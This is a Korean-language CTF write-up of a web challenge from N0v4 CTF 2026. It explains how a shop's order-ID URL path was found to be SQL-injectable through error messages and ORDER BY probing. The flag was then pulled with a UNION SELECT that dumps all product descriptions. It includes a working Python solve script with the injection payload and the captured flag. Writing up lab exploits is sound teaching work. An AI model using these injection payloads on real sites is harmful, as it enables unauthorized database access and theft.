---
{"title":"Can You Buy Flag?","date":"2026-11-28","category":"ctf","section":["나이츠 프론티어에서 팀을 모아 온라인 CTF 참여하기"],"tags":["N0v4CTF 2026","나이츠 프론티어","web"],"summary":"N0v4 CTF 2026 web 문제 풀이."}
---

# Can You Buy Flag?

[대회 후기](/posts/2026-11-29-knights-frontier-online-ctf.html)

## 요약

`/buy/<주문 ID>`의 주문 ID가 SQL 질의에 그대로 들어간다. `UNION SELECT`로 가짜 상품 행을 만들고, 그 행의 설명 칸에 숨겨진 상품의 설명을 넣어 플래그를 응답에서 읽었다.

## 풀이 원리

상점은 `/buy/<주문 ID>`로 상품을 조회한다.

`/buy/ORD-1001%27`처럼 `'`를 추가하자 서버가 `SQL Error: unrecognized token: "'ORD-1001''"`라고 응답했다. 이 오류는 주문 ID가 따옴표로 감싼 SQL 문자열에 들어간다는 단서다. `ORDER BY 6`은 동작하고 `ORDER BY 7`은 `should be between 1 and 6`으로 실패해, 원래 조회 결과가 6열이라는 점을 확인했다.

`/buy/nope%27%20UNION%20SELECT%201,2,3,4,5,6--` 요청의 응답은 `Bought 3 ... FLAG: 6`이었다. 숫자 3이 상품 이름으로, 6이 설명으로 출력된다는 뜻이다. 네 번째 열은 가격이다. 이 가짜 행의 설명을 `products` 테이블의 모든 설명으로 바꾸면 숨겨진 상품 설명도 함께 출력된다.

실제 응답에는 `ORD-4869:Secret Flag Item:NVR{r4c3_c0nd1t10n_g0ph3r_un10n_sqli}`가 포함됐다. 상품 목록 화면에는 이 주문 ID가 나오지 않았다.

## 풀이 코드

### solve.py

```python
import re
from urllib.parse import quote

import requests

base = "https://chicken-comparable-temp-addresses.trycloudflare.com"
session = requests.Session()
session.get(base + "/", timeout=10).raise_for_status()

payload = (
    "nope' UNION SELECT 1,2,'ITEMS',0,5,"
    "(SELECT group_concat(order_id||':'||name||':'||description,' | ') "
    "FROM products)--"
)
response = session.get(base + "/buy/" + quote(payload, safe=""), timeout=10)
response.raise_for_status()

match = re.search(r"NVR\{[^}]+\}", response.text)
assert match, response.text
print(match.group())
```

## 결과

플랫폼 제출 결과: `correct: true`.

## 플래그

```text
NVR{r4c3_c0nd1t10n_g0ph3r_un10n_sqli}
```
